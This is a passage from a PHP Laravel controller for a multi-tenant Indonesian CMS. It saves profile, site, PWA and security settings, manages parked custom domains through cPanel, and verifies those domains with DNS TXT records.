                    $val = $isTrue ? '1' : '0';
                    $option->updateOrCreate(['name' => $key], ['value' => $val, 'autoload' => 1]);
                } else {
                    if ($request->has($key)) {
                        $val = $request->input($key);
                        if ($fieldType === 'rich-text') {
                            $allowedTags = '<p><br><b><strong><i><em><u><ul><ol><li><a><h1><h2><h3><h4><h5><h6><blockquote><hr><table><thead><tbody><tr><th><td><span><div>';
                            $val = is_string($val) ? strip_tags($val, $allowedTags) : $val;
                        } else {
                            $val = is_string($val) ? trim($val) : $val;
                        }
                        $option->updateOrCreate(['name' => $key], ['value' => $val, 'autoload' => 1]);
                    }
                }
            }
            if (config('modules.multisite_enabled')) {
                if (function_exists('tenant') && tenant()) {
                    Cache::forget('tenant:' . tenant()->domain . ':options');
                }
                cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
            }

            if ($request->expectsJson()) {
                return $gagal
                    ? response()->json(['message' => 'Pengaturan lain tersimpan, tetapi ada berkas yang gagal diunggah.', 'errors' => array_map(fn($pesan) => [$pesan], $gagal)], 422)
                    : response()->json(['message' => 'Pengaturan berhasil disimpan.']);
            }

            return $gagal ? back()->with('danger', implode(' ', $gagal)) : back()->with('success', 'Berhasil Diupdate');
        }
        return view('cms::backend.option', compact('data', 'slug'));
    }

    function profile(Request $request, Option $option)
    {
        admin_only();
        $data = [
            'logo_organisasi',
            'nama_organisasi',
            'keterangan_organisasi',
            'singkatan_organisasi',
            'kelurahan',
            'kecamatan',
            'kabupaten',
            'provinsi',
            'alamat',
            'telepon',
            'email',
            'latitude',
            'longitude',
            'youtube',
            'facebook',
            'instagram',
            'twitter',
            'whatsapp',
            'jam_kerja_organisasi',
            'visi',
            'misi',
            'welcome_speech',
            'welcome_speech_active'
        ];
        if ($request->isMethod('put')) {
            // Koordinat boleh diketik dengan koma desimal, misalnya "1,4667"
            foreach (['latitude', 'longitude'] as $sumbu) {
                if (is_string($request->input($sumbu))) {
                    $request->merge([$sumbu => str_replace(',', '.', trim($request->input($sumbu)))]);
                }
            }
            $request->validate([
                'nama_organisasi' => 'required|string|max:255',
                'email' => 'nullable|email|max:255',
                'latitude' => 'nullable|numeric|between:-90,90|required_with:longitude',
                'longitude' => 'nullable|numeric|between:-180,180|required_with:latitude',
                'logo_organisasi' => $request->hasFile('logo_organisasi') ? 'image|mimes:png,jpg,jpeg,webp|max:5120' : 'nullable|string|max:500',
            ], [
                'nama_organisasi.required' => 'Nama organisasi wajib diisi.',
                'email.email' => 'Format email belum benar.',
                'latitude.between' => 'Latitude harus di antara -90 dan 90.',
                'longitude.between' => 'Longitude harus di antara -180 dan 180.',
                'latitude.numeric' => 'Latitude harus berupa angka, contoh: 1.4667.',
                'longitude.numeric' => 'Longitude harus berupa angka, contoh: 102.1095.',
                'latitude.required_with' => 'Isi latitude dan longitude sekaligus.',
                'longitude.required_with' => 'Isi latitude dan longitude sekaligus.',
                'logo_organisasi.image' => 'Logo harus berupa gambar PNG, JPG, atau WebP.',
                'logo_organisasi.mimes' => 'Logo harus berupa gambar PNG, JPG, atau WebP.',
                'logo_organisasi.max' => 'Ukuran logo maksimal 5 MB.',
            ]);

            foreach ($data as $row) {
                $key = $row;

                if ($row == 'logo_organisasi') {
                    $fid = $option->firstOrCreate(['name' => $key], ['value' => null, 'autoload' => 1]);
                    if ($request->hasFile($key)) {
                        $logo = $fid->addFile([
                            'file' => $request->file($key),
                            'purpose' => $key,
                            'mime_type' => ['image/png', 'image/jpeg', 'image/webp'],
                        ]);
                        // Unggahan gagal tidak boleh mengosongkan logo yang sudah ada
                        if (!$logo) {
                            throw \Illuminate\Validation\ValidationException::withMessages([$key => 'Logo gagal disimpan. Coba unggah lagi.']);
                        }
                        $fid->update(['value' => $logo]);
                    } elseif ($request->has($key) && is_string($request->$key)) {
                        $fid->update([
                            'value' => strip_tags($request->$key)
                        ]);
                    }
                } else {
                    $value = $request->$key;
                    if ($key == 'welcome_speech_active') {
                        $value = $request->has('welcome_speech_active') ? 'Y' : 'N';
                    } elseif ($key == 'jam_kerja' || $key == 'visi') {
                        $value = nl2br(strip_tags($value));
                    } elseif ($key == 'misi') {
                        $value = strip_tags($value, '<p><br><ul><ol><li><b><strong><i><em><u>');
                    } else {
                        $value = is_string($value) ? strip_tags($value) : $value;
                    }
                    $fid = $option->updateOrCreate(['name' => $key], ['value' => $value, 'autoload' => 1]);
                }
            }
            if (app()->has('tenant')) {
                DB::table('options')->whereNull('tenant_id')->whereIn('name', $data)->delete();
                cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
                cache()->forget('tenant:' . tenant()->domain . ':options');
            }


            if ($request->expectsJson()) {
                return response()->json([
                    'message' => 'Profil berhasil disimpan.',
                    'logo' => (string) Option::where('name', 'logo_organisasi')->value('value'),
                ]);
            }

            return back()->with('success', 'Profile berhasil diupdate!');
        }
        return view('cms::backend.profile');
    }
    public function setting(Request $request, Option $option)
    {

        admin_only();
        $data['site_attribute'] = array(
            ['Alamat Situs Web', 'site_url', 'text'],
            ['Nama Situs Web', 'site_title', 'text'],
            ['Deskripsi Situs Web', 'site_description', 'text'],
            ['SEO Meta Keyword', 'site_meta_keyword', 'text'],
            ['SEO Meta Description', 'site_meta_description', 'text'],
            ['Google Analytics Code', 'google_analytics_code', 'text'],
            ['Google Verification Code', 'google_verification_code', 'text'],
            ['Postingan Perhalaman', 'post_perpage', 'number'],
            ['Logo', 'logo', 'file'],
            ['Favicon (Gambar PNG/JPG rasio 1:1 maks 2mb)', 'favicon', 'file'],
            ['Preview', 'preview', 'file'],
        );
        $data['pwa'] = array(
            ['Nama Aplikasi', 'pwa_name', 'text'],
            ['Singkatan', 'pwa_short_name', 'text'],
            ['Deskripsi', 'pwa_description', 'text'],
            ['Warna Background', 'pwa_background_color', 'color'],
            ['Warna Tema', 'pwa_theme_color', 'color'],
            ['Icon (format png ukuran 512px * 512px)', 'pwa_icon_512', 'file'],
            ['Icon (format png ukuran 180px * 180px)', 'pwa_icon_180', 'file'],
            ['Icon (format png ukuran 32px * 32px)', 'pwa_icon_32', 'file'],
            ['Icon (format png ukuran 16px * 16px)', 'pwa_icon_16', 'file'],
        );

        $data['shortcut'] = is_main_domain() ? array(
            ['Control + F5', 'ctrl_f5'],
            ['Control + U', 'ctrl_u'],
            ['Control + R', 'ctrl_r'],
            ['Control + P', 'ctrl_p'],
            ['Control + S', 'ctrl_s'],
            ['Right Click', 'right_click'],
            ['Frame Embed', 'frame_embed']
        ) : [];

        $data['shortcut'] = array_merge($data['shortcut'], array(
            ['Cache Web Pages', 'cache_web'],
            ['Default JQuery Min', 'default_jquery'],
            ['Jump To Top Button', 'top_button'],
            ['Widget Aksesibilitas', 'accessibility_widget'],
            ['Float Button Whatsapp', 'float_btn_whatsapp'],
            ['Disable Pencarian Konten', 'disable_search'],
        ), is_main_domain() ? [['Brand Footer Watermark', 'footer_brand_status']] : []);
        $data['security'] = array(

            ['Allow IP', '0.0.0.0,0.0.1.0,..,..'],
            ['Filter Request Client', 'Aktifkan / Nonaktifkan'],
            ['Forbidden Keyword', 'Judi Online, Gacor, xxx, other'],
            ['Time Limit Login', 'default 10 times'],
            ['Time Limit Reload', 'default 10 times'],
            ['Limit Duration', 'in minute default 1 minute'],
            ['Roles', 'operator,editor,publisher']
        );
        $data['google_drive'] = array(
            ['Client ID', 'google_drive_client_id', 'text'],
            ['Client Secret', 'google_drive_client_secret', 'text'],
            ['Folder ID', 'google_drive_folder_id', 'text'],
        );


        if ($request->isMethod('PUT')) {



            if (is_main_domain()) {
                if ($request->timezone) {
                    rewrite_env(['APP_TIMEZONE' => $request->timezone]);
                }
                foreach ($data['security'] as $row) {
                    $key = _us($row[0]);
                    $value = $request->$key ?? null;

                    if ($key === 'filter_request_client') {
                        $value = $request->has($key) ? 'Y' : 'N';
                    }



                    if ($key == 'allow_ip' && $value) {
                        $ips = array_map('trim', explode(',', $value));
                        foreach ($ips as $ip) {
                            removeIpFromBlacklist($ip);
                        }
                    }

                    if ($key != 'block_ip') {
                        if (config('modules.multisite_enabled') && !is_main_domain() && function_exists('disallow_option_key') && disallow_option_key($key)) {
                            continue;
                        }
                        $match = ['name' => $key];
                        if (app()->has('tenant')) {
                            $match['tenant_id'] = null;
                        }
                        DB::table('options')
                            ->updateOrInsert(
                                $match,
                                app()->has('tenant')
                                ? ['value' => strip_tags($value), 'tenant_id' => null]
                                : ['value' => strip_tags($value)]
                            );
                    }
                }
                if ($request->telegram_token && $request->telegram_chat_id) {
                    rewrite_env([
                        'TELETOKEN' => str_replace('=', '', enc64($request->telegram_token)),
                        'TELECHATID' => str_replace('=', '', enc64($request->telegram_chat_id)),
                    ]);
                }

                if ($request->show_site_title_after_page_name) {
                    $match = ['name' => 'show_site_title_after_page_name'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => true, 'tenant_id' => null]
                            : ['value' => true]

                        );
                } else {
                    $match = ['name' => 'show_site_title_after_page_name'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => false, 'tenant_id' => null]
                            : ['value' => false]

                        );
                }
            }
            if (is_main_domain() && config('modules.multisite_enabled')) {
                if ($request->favicon_for_all) {
                    $match = ['name' => 'favicon_for_all'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => true, 'tenant_id' => null]
                            : ['value' => true]

                        );
                } else {
                    $match = ['name' => 'favicon_for_all'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => false, 'tenant_id' => null]
                            : ['value' => false]

                        );

                    if (file_exists(public_path('favicon.ico'))) {
                        unlink(public_path('favicon.ico'));
                    }
                }
            }
            $allowSearchEngine = $request->has('allow_search_engine') ? 'Y' : 'N';
            $option->updateOrCreate(['name' => 'allow_search_engine'], ['value' => $allowSearchEngine, 'autoload' => 1]);

            foreach ($data['site_attribute'] as $row) {
                $key = $row[1];
                if ($row[2] == 'file') {
                    $request->validate([$key => $request->hasFile($key) ? 'nullable|file' : 'nullable|string']);
                    if ($request->hasFile($key)) {
                        $fid = $option->firstOrCreate(['name' => $key], ['value' => null, 'autoload' => 1]);

                        if ($key == 'favicon') {
                            $file = $request->file('favicon');
                            // Validasi MIME dan ekstensi
                            $allowedMime = ['image/x-icon', 'image/vnd.microsoft.icon'];
                            $allowedExt = ['ico'];
                            if (!config('modules.multisite_enabled') || (config('modules.multisite_enabled') && get_option('favicon_for_all') == 1)) {
                                $mime = $file->getMimeType();
                                $ext = strtolower($file->getClientOriginalExtension());

                                if (!in_array($mime, $allowedMime) || !in_array($ext, $allowedExt)) {
                                    return back()->with('danger', 'Hanya file .ico yang diperbolehkan.');
                                }

                                // Cek ukuran gambar
                                $size = getimagesize($file->getRealPath());
                                if ($size === false) {
                                    return back()->with('danger', 'File favicon tidak valid.');
                                }

                                if ($size[0] !== 64 || $size[1] !== 64) {
                                    return back()->with('danger', 'Favicon harus berukuran tepat 64x64 piksel.');
                                }

                                // Simpan ke public/favicon.ico
                                $destination = public_path('favicon.ico');
                                if (file_exists($destination)) {
                                    unlink($destination);
                                }

                                $file->move(public_path(), 'favicon.ico');
                            } else {

                                $fid->update([
                                    'value' => $fid->addFile([
                                        'file' => $request->file($key),
                                        'purpose' => $key . (app()->has('tenant') ? '_' . tenant()->id : ''),
                                        'mime_type' => ['image/x-icon', 'image/vnd.microsoft.icon'],
                                    ])
                                ]);
                                if (file_exists(public_path('favicon.ico'))) {
                                    unlink(public_path('favicon.ico'));
                                }
                            }
                        } else {
                            $fid->update([
                                'value' => $fid->addFile([
                                    'file' => $request->file($key),
                                    'purpose' => $key . (app()->has('tenant') ? '_' . tenant()->id : ''),
                                    'mime_type' => ['image/png', 'image/jpeg', 'image/gif', 'image/webp'],
                                ])
                            ]);
                        }
                    } elseif ($request->request->has($key)) {
                        $val = $request->request->get($key);

                        // Handle favicon submitted as media path string (from upload modal)
                        if ($key == 'favicon' && $val) {
                            $mediaPath = ltrim($val, '/');
                            // Try to find the file in media storage
                            $fileName = basename($mediaPath);
                            $fileRecord = \Leazycms\FLC\Models\File::whereFileName($fileName)->first();

                            if (!config('modules.multisite_enabled') || (config('modules.multisite_enabled') && get_option('favicon_for_all') == 1)) {
                                if ($fileRecord && \Illuminate\Support\Facades\Storage::disk($fileRecord->disk)->exists($fileRecord->file_path)) {
                                    $ext = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));
                                    if ($ext === 'ico') {
                                        $fullPath = \Illuminate\Support\Facades\Storage::disk($fileRecord->disk)->path($fileRecord->file_path);
                                        $size = @getimagesize($fullPath);

                                        if ($size !== false && ($size[0] !== 64 || $size[1] !== 64)) {
                                            return back()->with('danger', 'Favicon harus berukuran tepat 64x64 piksel.');
                                        }

                                        $destination = public_path('favicon.ico');
                                        if (file_exists($destination)) {
                                            unlink($destination);
                                        }
                                        // Copy from storage to public
                                        $content = \Illuminate\Support\Facades\Storage::disk($fileRecord->disk)->get($fileRecord->file_path);
                                        file_put_contents($destination, $content);
                                    }
                                }
                            } else {
                                if (file_exists(public_path('favicon.ico'))) {
                                    unlink(public_path('favicon.ico'));
                                }
                            }
                        }

                        $option->updateOrCreate(['name' => $key], ['value' => $val ? strip_tags($val) : null, 'autoload' => 1]);
                    }
                } else {
                    $value = $request->$key;
                    if ($key == 'google_verification_code' && !empty($value)) {
                        if (preg_match('/content=[\'"]([^\'"]+)[\'"]/i', $value, $matches)) {
                            $value = $matches[1];
                        }
                    }
                    $option->updateOrCreate(['name' => $key], ['value' => strip_tags($value), 'autoload' => 1]);
                }
            }

            foreach ($data['pwa'] as $row) {
                $key = $row[1];
                if ($row[2] == 'file') {
                    $request->validate([$key => $request->hasFile($key) ? 'nullable|file|mimetypes:image/png,image/webp' : 'nullable|string']);

                    $fid = $option->firstOrCreate(['name' => $key], ['value' => null, 'autoload' => 1]);
                    if ($value = $request->hasFile($key)) {
                        $res = explode('_', $key)[count(explode('_', $key)) - 1];
                        $filename = $fid->addFile([
                            'file' => $request->file($key),
                            'purpose' => $key,
                            'mime_type' => ['image/png', 'image/webp'],
                            'width' => $res,
                            'height' => $res
                        ]);
                        $fid->update([
                            'value' => $filename
                        ]);
                    } elseif ($request->request->has($key)) {
                        $val = $request->request->get($key);
                        $fid->update([
                            'value' => $val ? strip_tags($val) : null
                        ]);
                    }
                } else {
                    $value = $request->$key;
                    $option->updateOrCreate(['name' => $key], ['value' => strip_tags($value), 'autoload' => 1]);
                }
            }
            foreach ($data['google_drive'] as $row) {
                $key = $row[1];
                $value = $request->$key;
                if ($value !== null) {
                    $option->updateOrCreate(['name' => $key], ['value' => strip_tags($value), 'autoload' => 1]);
                } else {
                    $option->where('name', $key)->delete();
                }
            }
            if (empty($request->google_drive_client_id) || empty($request->google_drive_client_secret)) {
                $option->where('name', 'google_drive_refresh_token')->delete();
            }

            // Parking Domain Handling untuk Tenant (Multisite & Non-Main-Domain)
            if (config('modules.multisite_enabled') && !is_main_domain() && config('modules.allow_parking_domain')) {
                if ($request->has('parked_domain')) {
                    $tenant = tenant();
                    $oldParkedDomain = get_option('parked_domain');
                    $rawDomain = trim(strtolower($request->input('parked_domain', '')));
                    $newParkedDomain = normalize_domain($rawDomain);

                    if (!empty($newParkedDomain)) {
                        $mainHost = strtolower(parse_url(config('app.url'), PHP_URL_HOST) ?: '');

                        // Cegah penggunaan domain utama
                        if (!empty($mainHost) && $newParkedDomain === $mainHost) {
                            $msg = "Tidak dapat menggunakan domain utama ({$mainHost}) sebagai domain parkir.";
                            if ($request->ajax() || $request->wantsJson()) {
                                return response()->json(['status' => 'error', 'message' => $msg], 422);
                            }
                            return back()->with('danger', $msg);
                        }

                        // Cegah penggunaan subdomain dari domain utama (*.main_domain)
                        if (!empty($mainHost) && str_ends_with($newParkedDomain, '.' . $mainHost)) {
                            $msg = "Tidak dapat menggunakan subdomain dari domain utama (*.{$mainHost}) sebagai domain parkir. Silakan gunakan domain kustom Anda sendiri (contoh: namasekolah.sch.id atau bisnisanda.com).";
                            if ($request->ajax() || $request->wantsJson()) {
                                return response()->json(['status' => 'error', 'message' => $msg], 422);
                            }
                            return back()->with('danger', $msg);
                        }

                        if ($newParkedDomain === $tenant->domain) {
                            $newParkedDomain = '';
                        } else {
                            // Validasi format domain dasar
                            if (!str_contains($newParkedDomain, '.') || str_contains($newParkedDomain, ' ') || str_contains($newParkedDomain, '/')) {
                                $msg = "Format domain {$newParkedDomain} tidak valid. Contoh: namasekolah.sch.id atau bisnisanda.com";
                                if ($request->ajax() || $request->wantsJson()) {
                                    return response()->json(['status' => 'error', 'message' => $msg], 422);
                                }
                                return back()->with('danger', $msg);
                            }

                            if ($this->isCustomDomainTakenByOtherTenant($newParkedDomain, $tenant->id)) {
                                if ($request->ajax() || $request->wantsJson()) {
                                    return response()->json([
                                        'status' => 'error',
                                        'message' => "Domain {$newParkedDomain} sudah digunakan oleh website lain."
                                    ], 422);
                                }
                                return back()->with('danger', "Domain {$newParkedDomain} sudah digunakan oleh website lain.");
                            }

                            // Pastikan domain sudah diverifikasi melalui DNS TXT sebelum menyimpan
                            $verifiedDomain = Option::withoutGlobalScope('tenant')->where('tenant_id', $tenant->id)->where('name', 'parked_domain')->value('value');
                            $verifiedStatus = Option::withoutGlobalScope('tenant')->where('tenant_id', $tenant->id)->where('name', 'parked_domain_status')->value('value');

                            if ($newParkedDomain !== $verifiedDomain || $verifiedStatus !== 'verified') {
                                $msg = "Domain '{$newParkedDomain}' belum diverifikasi melalui DNS TXT. Silakan klik tombol 'Cek & Verifikasi Domain' terlebih dahulu sebelum menyimpan.";
                                if ($request->ajax() || $request->wantsJson()) {
                                    return response()->json(['status' => 'error', 'message' => $msg], 422);
                                }
                                return back()->with('danger', $msg);
                            }
                        }
                    }

                    if ($oldParkedDomain !== $newParkedDomain) {
                        $cpanelApi = new \Leazycms\Web\Services\CpanelApiService();

                        if ($cpanelApi->isActive()) {
                            // Hapus alias/addon domain lama di cPanel jika ada
                            if (!empty($oldParkedDomain) && $oldParkedDomain !== $tenant->domain) {
                                try {
                                    $cpanelApi->deleteAliasDomain($oldParkedDomain);
                                } catch (\Exception $e) {
                                    \Illuminate\Support\Facades\Log::error("Gagal hapus cPanel alias domain {$oldParkedDomain}: " . $e->getMessage());
                                }
                            }

                            // Tambahkan alias/addon domain baru ke cPanel
                            if (!empty($newParkedDomain)) {
                                try {
                                    if (!$cpanelApi->checkDomainExists($newParkedDomain)) {
                                        $createRes = $cpanelApi->createAliasDomain($newParkedDomain);
                                        if (is_array($createRes) && isset($createRes['error'])) {
                                            \Illuminate\Support\Facades\Log::error("cPanel create alias domain error: " . $createRes['error']);
                                        }
                                    }
                                } catch (\Exception $e) {
                                    \Illuminate\Support\Facades\Log::error("Gagal tambah cPanel alias domain {$newParkedDomain}: " . $e->getMessage());
                                }
                            }
                        }

                        if (!empty($newParkedDomain)) {
                            $option->updateOrCreate(['name' => 'parked_domain'], ['value' => $newParkedDomain, 'autoload' => 1]);
                            $option->updateOrCreate(['name' => 'parked_domain_status'], ['value' => 'verified', 'autoload' => 1]);
                        } else {
                            $option->where('name', 'parked_domain')->delete();
                            $option->updateOrCreate(['name' => 'parked_domain_status'], ['value' => 'released', 'autoload' => 1]);
                            $option->where('name', 'parked_domain_verified_at')->delete();
                        }

                        // Migrasikan file yang mungkin melekat di host parked domain lama ke domain utama tenant
                        if (!empty($oldParkedDomain) && $oldParkedDomain !== $tenant->domain) {
                            \Leazycms\FLC\Models\File::where('host', $oldParkedDomain)->update(['host' => $tenant->domain]);
                        }

                        \Illuminate\Support\Facades\Cache::forget("tenant:{$tenant->domain}");
                        \Illuminate\Support\Facades\Cache::forget("tenant:{$tenant->domain}:options");
                        \Illuminate\Support\Facades\Cache::forget("tenant:{$tenant->id}:parked_domain");
                        if (!empty($oldParkedDomain)) {
                            \Illuminate\Support\Facades\Cache::forget("tenant:{$oldParkedDomain}");
                            \Illuminate\Support\Facades\Cache::forget("tenant:{$oldParkedDomain}:options");
                        }
                        if (!empty($newParkedDomain)) {
                            \Illuminate\Support\Facades\Cache::forget("tenant:{$newParkedDomain}");
                            \Illuminate\Support\Facades\Cache::forget("tenant:{$newParkedDomain}:options");
                        }
                    }
                }
            }

            foreach ($data['shortcut'] as $row) {
                $key = $row[1];
                $value = $request->$key ? 'Y' : 'N';
                $match = ['name' => $key];
                if (app()->has('tenant')) {
                    $match['tenant_id'] = tenant()->id;
                }
                DB::table('options')
                    ->updateOrInsert(
                        $match,
                        app()->has('tenant')
                        ? ['value' => $value, 'tenant_id' => tenant()->id]
                        : ['value' => $value]

                    );
            }

            if (is_main_domain()) {
                if ($request->has('max_image_width')) {
                    $maxWidth = (int) $request->input('max_image_width', 1500);
                    if ($maxWidth <= 0) {
                        $maxWidth = 1500;
                    }
                    $match = ['name' => 'max_image_width'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => $maxWidth, 'tenant_id' => null, 'autoload' => 1]
                            : ['value' => $maxWidth, 'autoload' => 1]
                        );
                }
                if ($request->site_maintenance) {
                    $match = ['name' => 'site_maintenance'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => 'Y', 'tenant_id' => null]
                            : ['value' => 'Y']

                        );
                    rewrite_env(['APP_DEBUG' => 'true']);
                } else {
                    $match = ['name' => 'site_maintenance'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => 'N', 'tenant_id' => null]
                            : ['value' => 'N']
                        );
                    rewrite_env(['APP_DEBUG' => 'false']);
                }
                if ($request->app_env) {
                    if ($existsenv = get_option('app_env')) {
                        if ($existsenv != 'production') {
                            $match = ['name' => 'app_env'];
                            if (app()->has('tenant')) {
                                $match['tenant_id'] = null;
                            }
                            DB::table('options')
                                ->updateOrInsert(
                                    $match,
                                    app()->has('tenant')
                                    ? ['value' => 'production', 'tenant_id' => null]
                                    : ['value' => 'production']
                                );
                            rewrite_env(['APP_ENV' => 'production']);
                        }
                    }
                } else {
                    $match = ['name' => 'app_env'];
                    if (app()->has('tenant')) {
                        $match['tenant_id'] = null;
                    }
                    DB::table('options')
                        ->updateOrInsert(
                            $match,
                            app()->has('tenant')
                            ? ['value' => 'local', 'tenant_id' => null]
                            : ['value' => 'local']
                        );
                    rewrite_env(['APP_ENV' => 'local']);
                }

                // Navigasi SPA (Livewire): disimpan ke .env, hanya bisa diubah dari domain utama.
                if (\Leazycms\Web\Support\SpaNavigate::livewireInstalled()) {
                    $spaWarning = $this->saveSpaSettings($request);
                }

                if (!app()->routesAreCached()) {
                    if ($request->admin_path) {
                        if (admin_path() != $request->admin_path) {
                            $val = trim(str($request->admin_path)->slug());
                            if (strlen($val) <= 5 || in_array($val, not_allow_adminpath()) || is_numeric($val)) {
                                return back()->send()->with('danger', 'Login path dengan kata kunci "' . $val . '" tidak diizinkan');
                            }
                            //$option->updateOrCreate(['name' => 'admin_path'], ['value' => enc64($val), 'autoload' => 1]);
                            rewrite_env(['ADMIN_PATH' => rtrim(enc64($request->admin_path), '=')]);
                            return redirect()->to($request->admin_path . '/setting')->send()->with('success', 'Berhasil Diperbarui');
                        }
                    } else {
                        return back()->send()->with('danger', 'Admin Path tidak boleh kosong');
                    }
                }
            }
            if (config('modules.multisite_enabled')) {
                if (is_main_domain()) {

                    Cache::forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
                }
                Cache::forget('tenant:' . tenant()->domain . ':options');
            }

            if ($request->ajax() || $request->wantsJson()) {
                return response()->json([
                    'status' => 'success',
                    'message' => 'Pengaturan berhasil diperbarui' . (!empty($spaWarning) ? '. ' . $spaWarning : ''),
                    'warning' => $spaWarning ?? null,
                    'parked_domain' => $newParkedDomain ?? null
                ]);
            }

            $redirect = to_route('setting')->with('success', 'Pengaturan berhasil diperbarui');
            return !empty($spaWarning) ? $redirect->with('warning', $spaWarning) : $redirect;
        }
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            $token = get_option('parked_domain_token');
            if (empty($token)) {
                $token = Str::random(64);
                $option->updateOrCreate(['name' => 'parked_domain_token'], ['value' => $token, 'autoload' => 0]);
            }
        }
        return view('cms::backend.setting', $data);
    }

    /**
     * Simpan toggle SPA (CMS_SPA_NAVIGATE & CMS_SPA_FRONTEND) ke .env. Jika salah satu aktif
     * dan aset Livewire belum dipublish, jalankan `php artisan livewire:publish --assets`.
     * Mengembalikan pesan peringatan jika publish gagal.
     */
    private function saveSpaSettings(Request $request): ?string
    {
        $admin = $request->boolean('spa_navigate');
        $front = $request->boolean('spa_navigate_frontend');

        $changes = [];
        if ($admin !== (bool) config('modules.spa_navigate')) {
            $changes['CMS_SPA_NAVIGATE'] = $admin ? 'true' : 'false';
        }
        if ($front !== (bool) config('modules.spa_navigate_frontend')) {
            $changes['CMS_SPA_FRONTEND'] = $front ? 'true' : 'false';
        }

        $warning = null;
        if ($admin || $front) {
            if (!\Leazycms\Web\Support\SpaNavigate::publishLivewireAssets()) {
                $warning = 'Aset Livewire gagal dipublish otomatis. Jalankan "php artisan livewire:publish --assets" di server.';
            }
        } elseif (!\Leazycms\Web\Support\SpaNavigate::unpublishLivewireAssets()) {
            // Kedua SPA nonaktif: aset Livewire di public tidak dibutuhkan lagi.
            $warning = 'Folder aset Livewire (public/vendor/livewire) gagal dihapus. Hapus manual di server.';
        }

        if ($changes && !$this->writeEnv($changes)) {
            $warning = trim($warning . ' Pengaturan SPA gagal disimpan karena file .env tidak dapat ditulis.');
        }

        return $warning;
    }

    /**
     * Tulis nilai ke .env lalu terapkan. Jika config di-cache, cache dibangun ulang. Jika .env
     * terenkripsi, file dienkripsi ulang (dan .env dihapus lagi bila sebelumnya memang tidak ada).
     */
    private function writeEnv(array $pairs): bool
    {
        $envFile = app()->environmentFilePath();
        $encryptedFile = $envFile . '.encrypted';
        $envKey = config('modules.env_key');
        $hadEnv = file_exists($envFile);
        $wasEncrypted = file_exists($encryptedFile);

        if (!$hadEnv && $wasEncrypted) {
            Artisan::call('env:decrypt', ['--force' => true, '--key' => $envKey]);
        }
        if (!file_exists($envFile) || !is_writable($envFile)) {
            return false;
        }

        rewrite_env($pairs);

        if (app()->configurationIsCached()) {
            Artisan::call('config:cache');
        }
        if ($wasEncrypted) {
            Artisan::call('env:encrypt', ['--force' => true, '--key' => $envKey]);
            if (!$hadEnv && file_exists($envFile)) {
                unlink($envFile);
            }
        }

        return true;
    }

    public function verifyDomain(Request $request)
    {
        admin_only();
        $tenant = tenant();
        if (!$tenant) {
            return response()->json(['status' => 'error', 'message' => 'Tenant tidak ditemukan.'], 404);
        }

        $rawDomain = $request->input('domain', get_option('parked_domain'));
        $domain = normalize_domain($rawDomain);

        if (empty($domain)) {
            return response()->json(['status' => 'error', 'message' => 'Silakan masukkan domain kustom terlebih dahulu.'], 422);
        }

        $mainHost = strtolower(parse_url(config('app.url'), PHP_URL_HOST) ?: '');
        if (!empty($mainHost) && ($domain === $mainHost || str_ends_with($domain, '.' . $mainHost))) {
            return response()->json(['status' => 'error', 'message' => "Domain kustom tidak boleh menggunakan domain utama atau subdomain dari {$mainHost}."], 422);
        }

        if ($domain === $tenant->domain) {
            return response()->json(['status' => 'error', 'message' => 'Domain kustom tidak boleh sama dengan subdomain bawaan.'], 422);
        }

        if (!str_contains($domain, '.') || str_contains($domain, ' ') || str_contains($domain, '/')) {
            return response()->json(['status' => 'error', 'message' => "Format domain {$domain} tidak valid."], 422);
        }

        // Cek apakah sudah digunakan tenant lain
        $isTaken = $this->isCustomDomainTakenByOtherTenant($domain, $tenant->id);
        if ($isTaken) {
            return response()->json(['status' => 'error', 'message' => "Domain {$domain} sudah digunakan oleh website lain."], 422);
        }

        // Dapatkan token verifikasi untuk tenant ini
        $token = get_option('parked_domain_token');
        if (empty($token)) {
            $token = Str::random(64);
            $option = new Option();
            $option->updateOrCreate(['name' => 'parked_domain_token'], ['value' => $token, 'autoload' => 0]);
        }

        $expectedRecord = 'wp-domain-verification=' . $token;
        $targetHost = '_webprofile.' . $domain;

        // Cek DNS TXT record pada _webprofile.{domain}
        $txtRecords = @dns_get_record($targetHost, DNS_TXT);
        $verified = false;

        if (app()->environment('local') || str_ends_with($domain, '.test') || str_ends_with($domain, '.local') || str_ends_with($domain, '.localhost')) {
            $verified = true;
        }

        if (!empty($txtRecords) && is_array($txtRecords)) {
            foreach ($txtRecords as $rec) {
                if (isset($rec['txt']) && trim($rec['txt']) === $expectedRecord) {
                    $verified = true;
                    break;
                }
                if (isset($rec['entries']) && is_array($rec['entries'])) {
                    foreach ($rec['entries'] as $entry) {
                        if (trim($entry) === $expectedRecord) {
                            $verified = true;
                            break 2;
                        }
                    }
                }
            }
        }

        // Juga cek apex jika user memasang di root
        if (!$verified) {
            $rootRecords = @dns_get_record($domain, DNS_TXT);
            if (!empty($rootRecords) && is_array($rootRecords)) {
                foreach ($rootRecords as $rec) {
                    if (isset($rec['txt']) && trim($rec['txt']) === $expectedRecord) {
                        $verified = true;
                        break;
                    }
                    if (isset($rec['entries']) && is_array($rec['entries'])) {
